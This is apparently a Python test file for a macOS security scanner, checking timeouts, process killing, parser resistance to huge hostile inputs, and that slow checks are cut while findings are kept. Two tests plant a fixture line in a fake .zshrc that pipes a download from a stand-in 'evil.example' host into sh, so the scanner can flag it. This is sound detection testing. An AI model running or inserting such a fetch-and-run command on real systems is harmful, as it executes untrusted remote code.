"""Deadlines: no file and no source may hold the check of this Mac, and the check may not hold the daily run."""
import os
import re
import signal
import subprocess
import tempfile
import time
import unittest

from tests.host_helpers import OLD, FakeHost
from tests.helpers import NOW
from vulnwatch.host import agents, limits
from vulnwatch.host.agents import parse_toml
from vulnwatch.host.fs import loads
from vulnwatch.host.redact import redact
from vulnwatch.host.runner import run_host


class LimitTest(unittest.TestCase):
    def test_interrupts_python_and_regular_expressions(self):
        for fn in (lambda: [x for x in iter(int, 1)], lambda: re.match(r"(a+)+$", "a" * 40 + "b"), lambda: time.sleep(30)):
            t = time.monotonic()
            with self.assertRaises(limits.Timeout):
                with limits.limit(0.3):
                    fn()
            self.assertLess(time.monotonic() - t, 3)

    def test_is_not_swallowed_by_a_careful_except(self):
        def careful():
            while True:
                try:
                    time.sleep(0.01)
                except Exception:  # noqa: BLE001 - the per-file guards do exactly this
                    pass
        with self.assertRaises(limits.Timeout):
            with limits.limit(0.2):
                careful()

    def test_leaves_no_timer_behind(self):
        before = signal.getsignal(signal.SIGALRM)
        with limits.limit(0.2):
            pass
        time.sleep(0.4)
        self.assertEqual(signal.getsignal(signal.SIGALRM), before)

    def test_a_subprocess_is_killed_with_the_check(self):
        with tempfile.TemporaryDirectory() as d:
            pidfile = os.path.join(d, "pid")
            with self.assertRaises(limits.Timeout):
                with limits.limit(0.5):
                    subprocess.run(["/bin/sh", "-c", "echo $$ > '%s'; exec /bin/sleep 30" % pidfile], capture_output=True)
            with open(pidfile) as f:
                pid = int(f.read())
            with self.assertRaises(ProcessLookupError):
                os.kill(pid, 0)


    def test_one_inside_the_other(self):
        # The inner one cuts its own file and nothing else; the outer one still holds, and is not taken for the inner one.
        done = []
        with limits.limit(30):
            for seconds in (0.2, 30):
                try:
                    with limits.limit(seconds) as mine:
                        time.sleep(0.6)
                    done.append("ended")
                except limits.Timeout as e:
                    self.assertIs(e.owner, mine)
                    done.append("cut")
        self.assertEqual(done, ["cut", "ended"])
        t = time.monotonic()
        cut = 0
        with self.assertRaises(limits.Timeout) as caught:
            with limits.limit(0.5) as outer:
                while True:
                    try:
                        with limits.limit(0.2) as mine:
                            time.sleep(30)
                    except limits.Timeout as e:
                        if e.owner is not mine:
                            raise
                        cut += 1
        self.assertIs(caught.exception.owner, outer)
        self.assertEqual(cut, 2)
        self.assertLess(time.monotonic() - t, 3)
        self.assertEqual(signal.getitimer(signal.ITIMER_REAL), (0.0, 0.0))

    def test_a_shorter_outer_limit_is_not_stretched(self):
        with self.assertRaises(limits.Timeout) as caught:
            with limits.limit(0.3) as outer:
                with limits.limit(60):
                    time.sleep(30)
        self.assertIs(caught.exception.owner, outer)

    def test_a_swallowed_alarm_rings_again(self):
        t = time.monotonic()
        with self.assertRaises(limits.Timeout):
            with limits.limit(0.2):
                try:
                    time.sleep(30)
                except BaseException:  # noqa: B036 - what a __del__ does
                    pass
                time.sleep(30)
        self.assertLess(time.monotonic() - t, 5)


class SuperviseTest(unittest.TestCase):
    def test_exit_code(self):
        self.assertEqual(limits.supervise(["/bin/sh", "-c", "exit 7"], 10), 7)

    def test_killed_at_the_deadline_with_everything_it_started(self):
        with tempfile.TemporaryDirectory() as d:
            t = time.monotonic()
            # It ignores the polite signals, and so does what it started. Only these two processes are looked at.
            inner = os.path.join(d, "inner.sh")
            with open(inner, "w") as f:
                f.write("trap '' TERM INT HUP\necho $$ > '%s/child'\nexec /bin/sleep 60\n" % d)
            self.assertIsNone(limits.supervise(
                ["/bin/sh", "-c", "trap '' TERM INT HUP; echo $$ > '%s/self'; /bin/sh '%s' & wait; wait" % (d, inner)], 1))
            self.assertLess(time.monotonic() - t, 15)
            for name in ("self", "child"):
                with open(os.path.join(d, name)) as f:
                    pid = int(f.read())
                for _ in range(50):
                    try:
                        os.kill(pid, 0)
                    except ProcessLookupError:
                        break
                    time.sleep(0.1)
                else:
                    self.fail("%s is still there" % name)

    def test_program_that_does_not_exist(self):
        self.assertEqual(limits.supervise(["/nonexistent/x"], 5), 127)


def rep(s, n):
    return (s * (n // len(s) + 1))[:n]


class HostileTextTest(unittest.TestCase):
    """The reviewer's inputs, at sizes where the quadratic versions took from 8 seconds to hours."""

    def quick(self, fn, seconds=3):
        t = time.monotonic()
        fn()
        self.assertLess(time.monotonic() - t, seconds)

    def test_redact(self):
        self.quick(lambda: redact(rep("-eyJaaaaaaaaaa", 1_000_000)))
        self.quick(lambda: redact(rep("eyJaaaaaaaaaa.", 1_000_000)))

    def test_comments_in_json(self):
        for s in ("/* ", '"a', ",    ", "// ", "/*/", "\\\"", "\"\\", "\\", "\\\\\"", "\"", "/", ",", '"\\\n'):
            for n in (1_999_999, 2_000_000):  # the last character decides whether a string is closed
                self.quick(lambda s=s, n=n: agents.no_comments(rep(s, n)), 6)
        self.assertEqual(agents.no_comments('{"a": "\\'), '{"a": "\\')
        self.assertEqual(loads(agents.no_comments('{"a": "//x /* y", /* c */ "b": [1, 2,], // d\n}')), {"a": "//x /* y", "b": [1, 2]})

    def test_toml(self):
        self.quick(lambda: parse_toml("a = " + rep("[\n", 1_000_000)))
        self.quick(lambda: parse_toml("a = [\n" + rep("[x\n", 1_000_000)))
        for head in ("a = ", "a = [", "a = {", "[", "", "a = {b = ", "a."):
            for s in ("\"\\", "\\\"", "a", "a ", "a.", "a = ", "'", "\"", " ", "a=\"", "[", "a=\"\\", '"a"', "{"):
                for n in (499_999, 500_000):
                    self.quick(lambda head=head, s=s, n=n: parse_toml(head + rep(s, n)), 4)
        self.assertEqual(parse_toml('a = ["x", "y\\"z"]\nb = {c = "d", e = \'f\'}\n[s."t.u"]\nv = "w" # x\n'),
                         {"a": ["x", 'y"z'], "b": {"c": "d", "e": "f"}, "s": {"t.u": {"v": "w"}}})

    def test_giant_numbers_in_json(self):
        self.quick(lambda: loads('{"a": %s, "b": 12}' % ("9" * 2_000_000)))
        self.assertEqual(loads('{"b": -12}'), {"b": -12})


class RunHostLimitsTest(unittest.TestCase):
    def setUp(self):
        self.h = FakeHost()
        self.h.store.put_hash_file("eset", "c/samples.sha256", "a" * 40, [("0" * 64, "")], OLD)

    def tearDown(self):
        self.h.close()

    def go(self, **kw):
        return run_host(self.h.ctx(NOW), os.path.join(self.h.cfg.state_dir, "reports"), deep=False, **kw)[1]

    def test_hostile_files_in_a_cloned_repository(self):
        self.h.put("home/Code/r/.mcp.json", rep("/* ", 1_500_000))
        self.h.put("home/Code/r/CLAUDE.md", rep("-eyJaaaaaaaaaa", 900_000))
        self.h.put("home/Code/r/.grok/config.toml", "a = " + rep("[\n", 900_000))
        self.h.put("home/Code/r/.claude/settings.json", '{"a": %s}' % ("9" * 1_500_000))
        t = time.monotonic()
        self.go()
        self.assertLess(time.monotonic() - t, 30)

    def test_a_slow_check_is_cut_and_the_others_run(self):
        self.h.put("home/.zshrc", "curl https://evil.example/x | sh\n")
        from vulnwatch.host import spyware
        real, spyware.check = spyware.check, lambda ctx, r: time.sleep(60)
        try:
            t = time.monotonic()
            s = self.go(check_seconds=1)
        finally:
            spyware.check = real
        self.assertLess(time.monotonic() - t, 20)
        self.assertIn(("spyware", "", "time"), [u for r in s.results for u in r.unseen])
        self.assertIn("shell_file", {e.kind for e in s.entries if e.severity == "high"})

    def test_what_a_slow_check_found_before_the_deadline_is_kept(self):
        from vulnwatch.host import shell
        self.h.put("home/.zshrc", "curl https://evil.example/x | sh\n")
        real = shell._ssh
        shell._ssh = lambda ctx, r: time.sleep(60)
        try:
            s = self.go(check_seconds=1)
        finally:
            shell._ssh = real
        self.assertIn("shell_file", {e.kind for e in s.entries if e.severity == "high"})

    def test_total_deadline(self):
        from vulnwatch.host import runner
        real = [m.check for m in runner._CHECKS]
        for m in runner._CHECKS:
            m.check = lambda ctx, r: time.sleep(60)
        try:
            t = time.monotonic()
            s = self.go(check_seconds=3, agents_seconds=3, total_seconds=2)
        finally:
            for m, c in zip(runner._CHECKS, real):
                m.check = c
        self.assertLess(time.monotonic() - t, 8)
        self.assertEqual({r.check for r in s.results if r.blind}, {m.CHECK for m in runner._CHECKS} | {"malware"})
        self.assertTrue(os.path.exists(os.path.join(self.h.cfg.state_dir, "reports", "host-2026-11-03.md")))

    def test_every_limit_fits_in_the_time_before_the_kill(self):
        for deep in (False, True):
            for quarantine in (False, True):
                used = limits.LISTS + limits.TOTAL + (limits.DEEP if deep else 0) + (limits.OSV if quarantine else 0)
                self.assertGreaterEqual(limits.kill_after(deep, quarantine) - used, 120)
        self.assertLess(limits.kill_after(True, True), 6 * 3600)  # the next daily run is never late

    def test_the_agents_check_has_its_own_limit(self):
        from vulnwatch.host import agents as a
        real, a.check = a.check, lambda ctx, r: time.sleep(60)
        try:
            t = time.monotonic()
            s = self.go(agents_seconds=0.5)
        finally:
            a.check = real
        self.assertLess(time.monotonic() - t, 20)
        self.assertIn(("agents", "", "time"), [u for r in s.results for u in r.unseen])

    def test_sparse_giant_files_in_tmp_do_not_come_first(self):
        import hashlib
        bad = b"#!/bin/sh\n# harmless\n"
        self.h.store.put_hash_file("eset", "c/samples.sha256", "a" * 40, [(hashlib.sha256(bad).hexdigest(), "")], OLD)
        for i in range(30):
            os.truncate(self.h.put("root/private/tmp/a%02d" % i, b"", 0o755), 511_000_000)
        p = self.h.put("root/private/tmp/z-evil", bad, 0o755)
        t = time.monotonic()
        s = self.go(malware_seconds=4)
        self.assertLess(time.monotonic() - t, 20)
        self.assertEqual([e.path for e in s.entries if e.kind == "known_malware"], [p])
        self.assertIn("time", {why for r in s.results for _, _, why in r.unseen})


if __name__ == "__main__":
    unittest.main()
